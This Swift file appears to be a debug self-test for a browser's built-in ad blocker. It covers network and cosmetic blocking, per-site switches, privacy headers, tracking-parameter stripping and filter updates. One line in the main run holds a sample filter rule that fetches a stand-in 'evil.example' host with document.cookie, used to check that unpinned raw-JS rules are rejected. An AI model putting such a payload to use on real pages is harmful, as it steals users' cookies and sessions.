#if DEBUG
import AppKit
import BlockerKit
import WebKit

/// Debug-only end-to-end checks of the ad blocker inside the app, offline (pages are
/// `loadSimulatedRequest`s; blocked requests go to `.invalid` hosts that never resolve):
/// network and cosmetic blocking in real tabs, the per-tab blocked counter, the
/// per-site switch in every preset's site menu (`SiteBlocking`) with reload, private
/// windows (session-only), Settings ▸ Shields exceptions (`shields.disable` /
/// `shields.enable`), the cookie-notice setting, and the global ad-blocking switch.
///
///   Kite -KiteBackground YES -KiteDataDir <dir> -restoreSession NO -agentAPIEnabled NO -KiteBlockerSelfTest YES
/// Prints "BLOCKER SELFTEST: n passed, m failed" and quits. A fresh data dir compiles
/// the lists first (~15 s); the test waits for that.
@MainActor
enum BlockerSelfTest {
    static func runIfRequested(_ app: AppDelegate) {
        guard AppDelegate.isBackground, LaunchArguments.bool("KiteBlockerSelfTest") else { return }
        SessionStore.shared.windowsProvider = nil
        let runner = Runner(app)
        DispatchQueue.main.asyncAfter(deadline: .now() + 180) {
            MainActor.assumeIsolated { runner.finish("timed out") }
        }
        Task { @MainActor in
            await runner.run()
            runner.finish(nil)
        }
    }

    @MainActor private final class Runner {
        let app: AppDelegate
        var passed = 0, failed = 0
        private let saved: [String: Any?]
        private static let keys = ["interface", "adBlocking", "blockCookieBanners", "stripTrackingParameters", "blockCloakedTrackers", "globalPrivacyControl"]

        init(_ app: AppDelegate) {
            self.app = app
            saved = Dictionary(uniqueKeysWithValues: Self.keys.map { ($0, UserDefaults.standard.object(forKey: $0)) })
        }

        func finish(_ reason: String?) {
            for (key, value) in saved {
                if let value { UserDefaults.standard.set(value, forKey: key) } else { UserDefaults.standard.removeObject(forKey: key) }
            }
            if let reason { print("  FAIL \(reason)"); failed += 1 }
            print("BLOCKER SELFTEST: \(passed) passed, \(failed) failed")
            fflush(stdout)
            exit(failed == 0 ? 0 : 1)
        }

        func check(_ condition: Bool, _ name: String, _ detail: @autoclosure () -> String = "") {
            if condition { passed += 1; print("  ok   \(name)") } else { failed += 1; print("  FAIL \(name) \(detail())") }
            fflush(stdout)
        }

        func sleep(_ seconds: Double) async { try? await Task.sleep(nanoseconds: UInt64(seconds * 1e9)) }

        func js(_ webView: WKWebView?, _ body: String) async -> String {
            guard let webView else { return "no web view" }
            let value = try? await webView.callAsyncJavaScript(body, arguments: [:], in: nil, contentWorld: .page)
            return value.map { "\($0)" } ?? "nil"
        }

        /// An ad page: a blocked script (generic `/script/oneAds.js` rule), a generic
        /// ad slot (`##.ad-slot-wrapper`) and a OneTrust cookie banner (EasyList Cookie).
        static func page(_ marker: String) -> String {
            """
            <!doctype html><html><head><title>\(marker)</title></head><body>
            <div class="ad-slot-wrapper" id="ad" style="height:90px">advertisement</div>
            <div id="onetrust-banner-sdk" style="height:60px">We use cookies</div>
            <div id="content">content \(marker)</div>
            <script src="https://kite-selftest.invalid/script/oneAds.js"></script>
            </body></html>
            """
        }

        func load(_ tab: Tab, _ url: String) async {
            tab.webView?.loadSimulatedRequest(URLRequest(url: URL(string: url)!), responseHTML: Self.page(url))
            for _ in 0..<50 {
                await sleep(0.1)
                if tab.webView?.isLoading == false, tab.webView?.url?.absoluteString == url { break }
            }
            await sleep(0.4)   // the blocked request's callback and the counter
        }

        /// Waits until the tab's page is `url` (or its prefix) and done loading.
        func waitFor(_ tab: Tab, _ prefix: String) async {
            for _ in 0..<60 {
                await sleep(0.1)
                if tab.webView?.isLoading == false, tab.webView?.url?.absoluteString.hasPrefix(prefix) == true { break }
            }
            await sleep(0.2)
        }

        /// Global Privacy Control, tracking parameters on cross-site navigations, `$redirect` stand-ins: real
        /// http loads from a loopback server (the request the server sees is what a site sees).
        func navigationPrivacy(_ model: BrowserModel) async {
            guard let server = try? SelfTestHTTPServer(route: { path in
                var response = SelfTestHTTPServer.Response()
                if path == "/first-load" {
                    response.body = Data("""
                      <!doctype html><title>First load</title><div id="ad" class="ad-slot-wrapper">ad</div>
                      <p id="content">Article</p><script src="/script/oneAds.js" onerror="window.adBlocked = true"></script>
                      """.utf8)
                } else if path.hasPrefix("/links") {
                    response.body = Data("<!doctype html><title>links</title><p>links</p>".utf8)
                } else if path.hasPrefix("/pixel") {
                    response.type = "image/gif"
                    response.body = Data(base64Encoded: "R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")!
                } else {
                    response.body = Data("<!doctype html><title>landing</title><img src='/pixel.gif'><p>landing</p>".utf8)
                }
                return response
            }) else { check(false, "privacy: loopback server"); return }
            let port = await server.start()
            defer { server.stop() }
            func requests(_ prefix: String) -> [String] { server.receivedRequests.filter { $0.hasPrefix("GET \(prefix)") } }
            func header(_ request: String, _ name: String) -> String? {
                request.split(separator: "\r\n").first { $0.lowercased().hasPrefix(name.lowercased() + ":") }
                    .map { $0.split(separator: ":", maxSplits: 1)[1].trimmingCharacters(in: .whitespaces) }
            }
            // Make a fresh web view, then restore its saved history. On both paths
            // the very first document must have its request and cosmetic rules.
            let firstURL = "http://127.0.0.1:\(port)/first-load"
            let firstTab = model.newTab(url: URL(string: firstURL))
            func checkFirstDocument(_ phase: String) async {
                await waitFor(firstTab, firstURL)
                let ad = await display(firstTab, "ad"), article = await display(firstTab, "content")
                let blocked = await js(firstTab.webView, "return String(window.adBlocked)")
                check(requests("/script/oneAds.js").isEmpty && blocked == "true",
                      "request blocked on the first document of a \(phase) tab", "blocked=\(blocked)")
                // The bundled AdGuard list exempts 127.0.0.1 from generic cosmetic hiding.
                check(ad == "block" && article == "block", "loopback hiding exception on a \(phase) tab",
                      "ad=\(ad), content=\(article)")
            }
            await checkFirstDocument("new")
            let tab = model.newTab(url: nil, select: true)
            firstTab.discard()
            check(firstTab.interactionState != nil, "the sleeping tab has a saved back list")
            model.select(firstTab)
            await checkFirstDocument("restored")
            model.select(tab)
            model.close(firstTab)
            _ = tab.makeWebView()
            let fallback = NavigationPrivacy.usesFallback ? " (macOS 14–26 path)" : ""

            // Global Privacy Control: header on the document and its subresources, and the JS property.
            Preferences.shared.globalPrivacyControl = true
            tab.load(URL(string: "http://127.0.0.1:\(port)/gpc-on")!)
            await waitFor(tab, "http://127.0.0.1:\(port)/gpc-on")
            let document = requests("/gpc-on").last, pixel = requests("/pixel.gif").last
            check(document.flatMap { header($0, "Sec-GPC") } == "1" && pixel.flatMap { header($0, "Sec-GPC") } == "1",
                  "GPC: Sec-GPC: 1 on the page and its image\(fallback)", "\(String(describing: document))")
            check(await js(tab.webView, "return String(navigator.globalPrivacyControl)") == "true", "GPC: navigator.globalPrivacyControl\(fallback)")
            if !NavigationPrivacy.usesFallback {
                Preferences.shared.globalPrivacyControl = false
                tab.load(URL(string: "http://127.0.0.1:\(port)/gpc-off")!)
                await waitFor(tab, "http://127.0.0.1:\(port)/gpc-off")
                let property = await js(tab.webView, "return String(navigator.globalPrivacyControl)")
                check(requests("/gpc-off").last.map { header($0, "Sec-GPC") == nil } == true && property != "true",
                      "GPC off in Settings: no header, no property", property)
                Preferences.shared.globalPrivacyControl = true
            }
            check(SettingsStore.keys.contains("globalPrivacyControl") && SettingsStore.keys.contains("stripTrackingParameters"),
                  "settings: GPC and link-tracking settings registered")

            // Tracking parameters: removed when the navigation crosses sites (typed / opened links count),
            // kept for a site's own links and with the setting off.
            Preferences.shared.stripTrackingParameters = true
            await sleep(0.1)
            tab.load(URL(string: "http://localhost:\(port)/landing1?fbclid=abc&utm_source=news&keep=1")!)
            await waitFor(tab, "http://localhost:\(port)/landing1")
            check(requests("/landing1").last?.hasPrefix("GET /landing1?keep=1 ") == true && tab.webView?.url?.query == "keep=1",
                  "link tracking: an opened link loses fbclid / utm_* before the request", "\(requests("/landing1"))")
            tab.load(URL(string: "http://127.0.0.1:\(port)/links")!)
            await waitFor(tab, "http://127.0.0.1:\(port)/links")
            _ = await js(tab.webView, "location.href = 'http://127.0.0.1:\(port)/landing2?fbclid=same&keep=2'; return ''")
            await waitFor(tab, "http://127.0.0.1:\(port)/landing2")
            check(requests("/landing2").last?.hasPrefix("GET /landing2?fbclid=same&keep=2 ") == true,
                  "link tracking: a site's own link keeps its parameters", "\(requests("/landing2"))")
            tab.load(URL(string: "http://127.0.0.1:\(port)/links")!)
            await waitFor(tab, "http://127.0.0.1:\(port)/links")
            _ = await js(tab.webView, "location.href = 'http://localhost:\(port)/landing3?gclid=x&keep=3'; return ''")
            await waitFor(tab, "http://localhost:\(port)/landing3")
            check(requests("/landing3").last?.hasPrefix("GET /landing3?keep=3 ") == true,
                  "link tracking: a link to another site loses gclid", "\(requests("/landing3"))")
            Preferences.shared.stripTrackingParameters = false
            await sleep(0.1)
            tab.load(URL(string: "http://localhost:\(port)/landing4?fbclid=kept")!)
            await waitFor(tab, "http://localhost:\(port)/landing4")
            check(requests("/landing4").last?.hasPrefix("GET /landing4?fbclid=kept ") == true, "link tracking off in Settings: parameters kept")
            Preferences.shared.stripTrackingParameters = true

            // With the ad blocker off the setting works on its own, and holds its list only until the response.
            func open(_ path: String, host: String = "localhost") async {
                await sleep(0.1)
                tab.load(URL(string: "http://\(host):\(port)\(path)")!)
                await waitFor(tab, "http://\(host):\(port)\(path.split(separator: "?")[0])")
            }
            Preferences.shared.adBlocking = false
            await open("/links", host: "127.0.0.1")
            await open("/landing5?fbclid=abc&utm_source=news&keep=5")
            check(requests("/landing5").last?.hasPrefix("GET /landing5?keep=5 ") == true && tab.webView?.url?.query == "keep=5",
                  "blocker off: an opened link still loses fbclid / utm_*", "\(requests("/landing5"))")
            let holds = tab.webView.map { ContentBlocker.shared.debugHoldsLinkList($0.configuration.userContentController) }
            check(holds == false && tab.blockedCount == 0, "blocker off: no list stays in the page", "\(String(describing: holds)) count=\(tab.blockedCount)")
            _ = await js(tab.webView, "location.href = 'http://localhost:\(port)/landing6?fbclid=same&keep=6'; return ''")
            await waitFor(tab, "http://localhost:\(port)/landing6")
            check(requests("/landing6").last?.hasPrefix("GET /landing6?fbclid=same&keep=6 ") == true, "blocker off: a site's own link keeps its parameters")
            _ = await js(tab.webView, "location.href = 'http://127.0.0.1:\(port)/landing7?gclid=x&keep=7'; return ''")
            await waitFor(tab, "http://127.0.0.1:\(port)/landing7")
            check(requests("/landing7").last?.hasPrefix("GET /landing7?keep=7 ") == true, "blocker off: a link to another site loses gclid", "\(requests("/landing7"))")
            Preferences.shared.stripTrackingParameters = false
            await open("/landing8?fbclid=kept")
            check(requests("/landing8").last?.hasPrefix("GET /landing8?fbclid=kept ") == true, "both off: parameters kept")
            Preferences.shared.stripTrackingParameters = true
            Preferences.shared.adBlocking = true
            await open("/links", host: "127.0.0.1")
            await open("/landing9?fbclid=abc&keep=9")
            check(requests("/landing9").last?.hasPrefix("GET /landing9?keep=9 ") == true, "blocker on again: the link loses fbclid")

            // `$redirect` stand-in (uBlock filters: gpt.js answered with a stub on every site): the page's calls work.
            let standIn = "https://standin.kite-selftest.example/"
            tab.webView?.loadSimulatedRequest(URLRequest(url: URL(string: standIn)!), responseHTML: """
            <!doctype html><title>stand-in</title><script>window.gptState = 'pending';</script>
            <script src="https://securepubads.g.doubleclick.net/tag/js/gpt.js" onload="window.gptState='loaded'" onerror="window.gptState='error'"></script>
            """)
            await waitFor(tab, standIn)
            await sleep(0.3)
            let gpt = await js(tab.webView, "return window.gptState + ' ' + typeof (window.googletag && googletag.pubads)")
            check(gpt == "loaded function", "stand-in: gpt.js answered by the googletag stub (page can call googletag.pubads)", gpt)
            check(tab.blockedCount >= 1, "stand-in: counted as blocked", "count=\(tab.blockedCount)")
            model.close(tab)
        }

        /// Adds an element of class `name` and returns its display once the blocker had time to answer.
        func late(_ tab: Tab, _ name: String, frame: Bool = false) async -> String {
            await js(tab.webView, """
            const d = \(frame ? "document.getElementById('late-frame').contentDocument" : "document");
            const e = d.createElement('div'); e.className = '\(name)'; e.textContent = 'x'; d.body.append(e);
            await new Promise(r => setTimeout(r, 400));
            return d.defaultView.getComputedStyle(e).display;
            """)
        }

        func shown(_ tab: Tab, _ name: String) async -> String {
            await js(tab.webView, "return getComputedStyle(document.getElementsByClassName('\(name)')[0]).display")
        }

        /// The pages' token filter (`GenericCosmetics.TokenFilter`) when the rules change under them: whatever the
        /// moment, a name only the new rules know is asked for, and its element hidden.
        func outdatedFilters(_ model: BrowserModel) async {
            let blocker = ContentBlocker.shared
            func versions() -> String { "\(blocker.debugTokenFilterVersions)" }
            func newTab(_ path: String) async -> Tab {
                let tab = model.newTab(url: nil, select: true)
                _ = tab.makeWebView()
                await load(tab, "https://filter.kite-selftest.example/\(path)")
                return tab
            }
            let first = blocker.debugTokenFilterVersions
            check(first.rules > 0 && first.rules == first.script, "token filter: new documents get the one of the rules in use", versions())
            blocker.debugAskedNames = []
            let open = await newTab("open")
            let unknown = await late(open, "qzhhh-one")
            check(unknown == "block" && blocker.debugAskedNames?.contains(".qzhhh-one") == false,
                  "token filter: a name no rule knows is not asked for", "\(unknown) \(blocker.debugAskedNames ?? [])")
            let names = blocker.debugRuleNames
            let list = (try? JSONSerialization.data(withJSONObject: names)).map { String(decoding: $0, as: UTF8.self) } ?? "[]"
            _ = await js(open.webView, """
            const names = \(list);
            const e = document.createElement('div');
            e.setAttribute('class', names.filter(n => n[0] === '.').map(n => n.slice(1)).join(' '));
            const ids = document.createElement('div');
            for (const n of names) if (n[0] === '#') { const c = document.createElement('i'); c.id = n.slice(1); ids.append(c); }
            document.body.append(e, ids);
            await new Promise(r => setTimeout(r, 2500));
            e.remove(); ids.remove(); return '';
            """)
            let missed = Set(names).subtracting(blocker.debugAskedNames ?? [])
            check(names.count > 20_000 && missed.isEmpty, "token filter: every id and class of the rules is asked for (\(names.count))",
                  "\(missed.count) missed, e.g. \(Array(missed.prefix(5)))")
            model.close(open)

            // The same rules once more: no new filter.
            check(await blocker.debugReplaceGenericRules(adding: [], announcing: true) && blocker.debugTokenFilterVersions == first,
                  "token filter: an update without new names leaves the pages alone", versions())

            // 1. An open page, rules replaced: names it kept quiet about before, names that come after, and frames.
            let page = await newTab("page")
            _ = await js(page.webView, "const f = document.createElement('iframe'); f.id = 'late-frame'; f.srcdoc = '<body>frame</body>'; document.body.append(f); await new Promise(r => setTimeout(r, 400)); return ''")
            let before = (await late(page, "qzaaa-early"), await late(page, "qzccc-inframe", frame: true))
            check(before == ("block", "block"), "token filter: elements shown before there are rules for them", "\(before)")
            let rules = [".qzaaa-early", ".qzbbb-after", ".qzccc-inframe", ".qzddd-newframe", "#qzkkk-id"]
            check(await blocker.debugReplaceGenericRules(adding: rules, announcing: true)
                  && blocker.debugTokenFilterVersions.rules > first.rules && blocker.debugTokenFilterVersions.script == blocker.debugTokenFilterVersions.rules,
                  "token filter: new rules, new version", versions())
            await sleep(0.5)
            check(await shown(page, "qzaaa-early") == "none", "rules replaced: an element already on an open page is hidden")
            check(await late(page, "qzbbb-after") == "none", "rules replaced: an element added later is hidden")
            check(await late(page, "qzccc-inframe", frame: true) == "none", "rules replaced: the same in a frame of the page")
            _ = await js(page.webView, "document.getElementById('late-frame').remove(); const f = document.createElement('iframe'); f.id = 'late-frame'; f.srcdoc = '<body>frame</body>'; document.body.append(f); await new Promise(r => setTimeout(r, 400)); return ''")
            check(await late(page, "qzddd-newframe", frame: true) == "none", "rules replaced: a frame the open page makes afterwards knows them")
            let fresh = await newTab("fresh")
            check(await late(fresh, "qzbbb-after") == "none", "rules replaced: a new page knows them")
            model.close(fresh)

            // 2. Between the rules and the scripts: a page made just then has the old filter.
            check(await blocker.debugReplaceGenericRules(adding: [".qzeee-between", ".qzlll-second"], announcing: false)
                  && blocker.debugTokenFilterVersions.script < blocker.debugTokenFilterVersions.rules, "token filter: rules in place, scripts not yet", versions())
            let between = await newTab("between")
            // Its first question already carries the old version, and the answer the new filter.
            check(await late(between, "qzeee-between") == "none", "a page made between the new rules and the new scripts hides by them")
            // An open page that asks nothing is told by the push …
            let quiet = await late(page, "qzeee-between")
            check(quiet == "block", "an open page with the old filter did not ask yet (what the push is for)", quiet)
            blocker.debugAnnounceGenericRules()
            await sleep(0.5)
            check(await shown(page, "qzeee-between") == "none", "… the push reaches it, and it asks for what it kept back")

            // 3. A page that missed the push (back/forward cache) asks for everything until it is told.
            check(await blocker.debugReplaceGenericRules(adding: [".qzfff-cached"], announcing: false), "token filter: rules replaced again", versions())
            _ = await js(page.webView, "window.dispatchEvent(new PageTransitionEvent('pageshow', { persisted: true })); return ''")
            check(await late(page, "qzfff-cached") == "none", "a page back from the back/forward cache asks for every name")
            blocker.debugAskedNames = []
            _ = await late(page, "qzggg-nobody")
            check(blocker.debugAskedNames?.contains(".qzggg-nobody") == false, "… until an answer brought the present filter", "\(blocker.debugAskedNames ?? [])")
            blocker.debugAnnounceGenericRules()
            model.close(between)
            model.close(page)

            // 4. The user's own rules (`additionalAdvancedRules`) come with the page's scripts, not through the filter.
            check(await blocker.debugSetAdditionalRules("filter.kite-selftest.example##.qziii-mine\nfilter.kite-selftest.example#$#.qzjjj-mine { display: none !important; }"),
                  "hand-written rules open")
            let mine = await newTab("mine")
            let (plain, css) = (await late(mine, "qziii-mine"), await late(mine, "qzjjj-mine"))
            check(css == "none", "hand-written rule: its element is hidden with the filter on", "##: \(plain), #$#: \(css)")
            model.close(mine)
            _ = await blocker.debugSetAdditionalRules(nil)
            _ = await blocker.debugReplaceGenericRules(adding: [], announcing: true)
            blocker.debugAskedNames = nil
        }

        func display(_ tab: Tab, _ id: String) async -> String {
            await js(tab.webView, "const e = document.getElementById('\(id)'); return e ? getComputedStyle(e).display : 'missing'")
        }

        var controller: BrowserWindowController? { app.windows.first }

        /// First launch (nothing compiled yet): one page per host is opened and reloaded all the while. The biggest
        /// trackers must be blocked long before the full lists are in (`StarterList`), and stay blocked while those
        /// take over. The addresses do not exist, so one that is let through is only a failed DNS lookup.
        func firstLaunch(_ model: BrowserModel) async {
            let hosts = ["doubleclick.net", "googlesyndication.com", "google-analytics.com", "taboola.com", "bidder.criteo.com"]
            var process = kinfo_proc(), size = MemoryLayout<kinfo_proc>.stride
            var name = [CTL_KERN, KERN_PROC, KERN_PROC_PID, getpid()]
            sysctl(&name, 4, &process, &size, nil, 0)
            let start = process.kp_proc.p_starttime
            let launched = Date(timeIntervalSince1970: Double(start.tv_sec) + Double(start.tv_usec) / 1e6)
            func now() -> Int { Int(Date().timeIntervalSince(launched) * 1000) }
            let tabs = hosts.map { _ in model.newTab(url: nil, select: false) }
            var blocked: [String: Int] = [:], dropped: [String] = [], loads = 0, gpt = "", ready = 0
            while !ContentBlocker.shared.isReady || blocked.count < hosts.count, now() < 150_000 {
                for (host, tab) in zip(hosts, tabs) {
                    tab.makeWebView().loadSimulatedRequest(URLRequest(url: URL(string: "https://first.kite-selftest.example/\(loads)")!), responseHTML:
                        "<!doctype html><title>\(loads)</title><script src=\"https://kite-selftest.\(host)/\(loads).js\"></script>")
                }
                for (host, tab) in zip(hosts, tabs) {
                    for _ in 0..<200 where tab.blockedCount == 0 || tab.webView?.title != "\(loads)" {
                        if blocked[host] == nil, tab.webView?.title == "\(loads)", tab.webView?.isLoading == false { break }   // let through
                        await sleep(0.02)
                    }
                    if tab.blockedCount > 0 { blocked[host] = blocked[host] ?? now() } else if blocked[host] != nil { dropped.append("\(host) at \(now()) ms") }
                }
                if gpt.isEmpty, blocked.count == hosts.count, !ContentBlocker.shared.isReady {
                    tabs[0].webView?.loadSimulatedRequest(URLRequest(url: URL(string: "https://first.kite-selftest.example/gpt")!), responseHTML: """
                        <!doctype html><title>gpt</title><script src="https://securepubads.g.doubleclick.net/tag/js/gpt.js" onload="window.gpt='loaded'" onerror="window.gpt='error'"></script>
                        """)
                    for _ in 0..<100 where !gpt.hasPrefix("loaded") {
                        await sleep(0.05)
                        gpt = await js(tabs[0].webView, "return window.gpt + ' ' + typeof (window.googletag && googletag.pubads)")
                    }
                }
                if ready == 0, ContentBlocker.shared.isReady { ready = now() }
                loads += 1
                await sleep(blocked.count < hosts.count ? 0.05 : 0.5)   // once they are blocked, leave the machine to the compiler
            }
            if ready == 0 { ready = now() }
            let metrics = ContentBlocker.shared.metrics
            let times = hosts.map { "\($0) \(blocked[$0].map { "\($0) ms" } ?? "never")" }.joined(separator: ", ")
            print("  first launch: blocked from \(times) after launch; starter \(Int(metrics.starterReadyMilliseconds)) ms, "
                  + "all lists \(Int(metrics.nativeReadyMilliseconds)) ms after start (compile \(Int(metrics.nativeCompileMilliseconds)) ms)")
            check(hosts.allSatisfy { (blocked[$0] ?? .max) < ready }, "first launch: the biggest trackers are blocked before the full lists have compiled",
                  "lists in by \(ready) ms; \(times)")
            check(dropped.isEmpty, "first launch: blocking never stops while the full lists take over (\(loads) reloads)", dropped.joined(separator: ", "))
            check(gpt == "loaded function", "first launch: gpt.js already answered by its stand-in", gpt)
            tabs.forEach(model.close)
        }

        func run() async {
            let started = Date()
            if !ContentBlocker.shared.isReady, let model = controller?.model { await firstLaunch(model) }
            await ContentBlocker.shared.whenReady()
            check(ContentBlocker.shared.isReady, "lists ready (\(Int(Date().timeIntervalSince(started) * 1000)) ms, \(ContentBlocker.shared.metrics.nativeListCount) WebKit lists, \(ContentBlocker.shared.metrics.nativeRuleCount) rules)")
            check(ContentBlocker.shared.metrics.nativeListCount >= 3, "ads shards + cookie list loaded")
            // Page-world code from filter lists: only what the app bundle pins (BlockerKit/RulePins).
            let blockerData = Bundle.main.resourceURL!.appendingPathComponent("Blocker", isDirectory: true)
            let pins = BlockerData.bundledPins(resources: blockerData)
            check(pins.count > 1000, "the app bundle carries the pinned raw-JS / trusted-scriptlet rules", "pins=\(pins.count)")
            check(pins.resolve("example.com#%#fetch('https://evil.example/?c=' + document.cookie);").isEmpty,
                  "a raw-JS rule the app was not built with is left out of a list update")
            check(BlockerData.catalog.allSatisfy { BlockerData.isAllowedListURL($0.url) }, "filter lists update over https only")
            check(Set(BlockerData.trustedListIDs).isSubset(of: ["adguard-base", "ublock-filters", "ublock-privacy", "ublock-badware",
                                                                "ublock-quick-fixes", "ublock-unbreak", "ublock-cookies"]),
                  "only AdGuard's and uBlock Origin's own lists are trusted", "\(BlockerData.trustedListIDs)")
            check(BlockerBridge.directory.path.hasPrefix(AppPaths.support.path), "-KiteDataDir run keeps its own blocker folder",
                  BlockerBridge.directory.path)
            // The scripts made ahead of the first page (AdvancedEngine.warm) are the ones it would get anyway.
            let pages = ["https://x.com/home", "https://www.youtube.com/watch?v=1", "https://index.hu/", "http://127.0.0.1/"].compactMap(URL.init)
            let warming = await ContentBlocker.shared.debugWarmingProblems(pages: pages)
            check(warming == [], "scripts prepared at launch are the ones made on demand, also when the rules change meanwhile",
                  "\(warming?.joined(separator: "; ") ?? "no engine")")
            guard let controller else { check(false, "a window"); return }
            let model = controller.model

            for preset in [Interface.brave, .arc] {
                Preferences.shared.interface = preset
                await sleep(0.5)
                let tab = model.newTab(url: nil, select: true)
                _ = tab.makeWebView()
                let url = "https://\(preset.rawValue).kite-selftest.example/article"
                await load(tab, url)
                let p = "[\(preset.rawValue)]"
                check(tab.blockedCount >= 1, "\(p) blocked request counted on the tab", "count=\(tab.blockedCount)")
                let (ad, content) = (await display(tab, "ad"), await display(tab, "content"))
                check(ad == "none" && content != "none", "\(p) generic ad slot hidden", "ad=\(ad) content=\(content)")
                check(await display(tab, "onetrust-banner-sdk") == "none", "\(p) cookie banner hidden (default on)")
                check(SiteBlocking.isAvailable(for: tab) && SiteBlocking.isOn(for: tab), "\(p) site switch available and on")
                check(SiteBlocking.site(of: tab) == "kite-selftest.example", "\(p) switch applies to the registrable domain")
                check(SiteBlocking.menuTitle(for: tab) == "Turn Off Ad Blocker for kite-selftest.example", "\(p) site menu title")
                if preset == .arc, let arc = controller.chrome as? ArcChrome {
                    check(arc.siteControlsMenu().items.contains { $0.title == SiteBlocking.menuTitle(for: tab) },
                          "\(p) Arc site controls menu has the switch")
                }

                SiteBlocking.set(false, for: tab)
                check(!SiteBlocking.isOn(for: tab) && !ContentBlocker.shared.isEnabled(for: "kite-selftest.example"),
                      "\(p) switched off for the site")
                await load(tab, url)
                check(tab.blockedCount == 0, "\(p) off: nothing blocked, counter 0", "count=\(tab.blockedCount)")
                check(await display(tab, "ad") != "none", "\(p) off: ad slot shown")
                check(SiteBlocking.menuTitle(for: tab) == "Turn On Ad Blocker for kite-selftest.example", "\(p) site menu offers turning it back on")
                SiteBlocking.set(true, for: tab)
                await load(tab, url)
                let adAgain = await display(tab, "ad")
                check(tab.blockedCount >= 1 && adAgain == "none", "\(p) back on after the switch")
                model.close(tab)
            }
            Preferences.shared.interface = .brave
            await sleep(0.3)

            // Internal pages: no switch.
            let blank = model.newTab(url: nil, select: true)
            check(!SiteBlocking.isAvailable(for: blank) && SiteBlocking.menuTitle(for: blank) == nil, "no switch on the new tab page")
            model.close(blank)

            // Settings ▸ Shields exceptions (the page's bridge calls).
            var reply: Any?
            _ = FeatureBridge.handle("shields.disable", ["site": "https://WWW.Example-Selftest.co.uk/path?q"], controller: controller,
                                     webView: nil) { value, _ in reply = value }
            check((reply as? [String: Any])?["site"] as? String == "example-selftest.co.uk"
                  && WebEngine.shared.blocker.disabledSites.contains("example-selftest.co.uk"), "settings: add an exception by URL")
            _ = FeatureBridge.handle("shields.disable", ["site": "not a site"], controller: controller, webView: nil) { value, _ in reply = value }
            check((reply as? [String: Any])?["error"] != nil, "settings: invalid exception refused")
            _ = FeatureBridge.handle("shields.enable", ["site": "example-selftest.co.uk"], controller: controller, webView: nil) { _, _ in }
            check(!WebEngine.shared.blocker.disabledSites.contains("example-selftest.co.uk"), "settings: remove an exception")
            // Every profile's Kite (a process each) shares the blocker folder (BlockerBridge.directory): an
            // exception made here keeps the ones another profile saved since this one started.
            let allowlist = BlockerBridge.directory.appendingPathComponent("BlockerKit/allowlist.json")
            try? JSONEncoder().encode(["other-profile-selftest.example"]).write(to: allowlist, options: .atomic)
            WebEngine.shared.blocker.setEnabled(false, for: "merge-selftest.example")
            let saved = Set((try? JSONDecoder().decode([String].self, from: Data(contentsOf: allowlist))) ?? [])
            check(saved == ["other-profile-selftest.example", "merge-selftest.example"],
                  "settings: an exception is saved next to the ones another profile saved meanwhile", "\(saved.sorted())")
            WebEngine.shared.blocker.setEnabled(true, for: "merge-selftest.example")
            WebEngine.shared.blocker.setEnabled(true, for: "other-profile-selftest.example")
            let cleared = (try? JSONDecoder().decode([String].self, from: Data(contentsOf: allowlist))) ?? ["unreadable"]
            check(cleared.isEmpty && WebEngine.shared.blocker.disabledSites.isEmpty,
                  "settings: the other profile's exception can be removed here too", "\(cleared)")
            check(SettingsStore.keys.contains("blockCookieBanners"), "settings: cookie-notice setting registered")
            check(SettingsStore.keys.contains("blockCloakedTrackers") && !Preferences.shared.blockCloakedTrackers
                  && !ContentBlocker.shared.blocksCloakedTrackers,
                  "settings: the CNAME-cloaked tracker list is an option, off by default")

            // Cookie notices setting.
            let tab = model.newTab(url: nil, select: true)
            _ = tab.makeWebView()
            Preferences.shared.blockCookieBanners = false
            check(!ContentBlocker.shared.blocksCookieNotices, "cookie setting off reaches the blocker")
            await load(tab, "https://cookies.kite-selftest.example/")
            let (banner, adOff) = (await display(tab, "onetrust-banner-sdk"), await display(tab, "ad"))
            check(banner != "none" && adOff == "none", "cookie setting off: banner shown, ads still hidden", "banner=\(banner) ad=\(adOff)")
            Preferences.shared.blockCookieBanners = true
            await load(tab, "https://cookies.kite-selftest.example/2")
            check(await display(tab, "onetrust-banner-sdk") == "none", "cookie setting on again: banner hidden")

            // Global switch.
            Preferences.shared.adBlocking = false
            await sleep(0.2)
            await load(tab, "https://global.kite-selftest.example/")
            let adGlobalOff = await display(tab, "ad")
            check(tab.blockedCount == 0 && adGlobalOff != "none", "ad blocking off in Settings: nothing blocked")
            check(!SiteBlocking.isAvailable(for: tab) && SiteBlocking.menuTitle(for: tab) == nil, "ad blocking off: no site switch")
            Preferences.shared.adBlocking = true
            await sleep(0.2)
            await load(tab, "https://global.kite-selftest.example/2")
            let adGlobalOn = await display(tab, "ad")
            check(tab.blockedCount >= 1 && adGlobalOn == "none", "ad blocking on again")
            model.close(tab)

            await navigationPrivacy(model)
            await outdatedFilters(model)

            // Private window: session-only.
            let privateController = app.openWindow(model: BrowserModel(isPrivate: true))
            do {
                let privateTab = privateController.model.newTab(url: nil, select: true)
                _ = privateTab.makeWebView()
                await load(privateTab, "https://private.kite-selftest.example/")
                SiteBlocking.set(false, for: privateTab)
                check(!ContentBlocker.shared.isEnabled(for: "private.kite-selftest.example", isPrivate: true)
                      && ContentBlocker.shared.isEnabled(for: "private.kite-selftest.example")
                      && !WebEngine.shared.blocker.disabledSites.contains("kite-selftest.example"),
                      "private window: switch applies for the session, not saved")
                ContentBlocker.shared.clearSessionOverrides()
                check(ContentBlocker.shared.isEnabled(for: "private.kite-selftest.example", isPrivate: true), "private window: forgotten with the session")
                privateController.window?.close()
            }
        }
    }
}
#endif
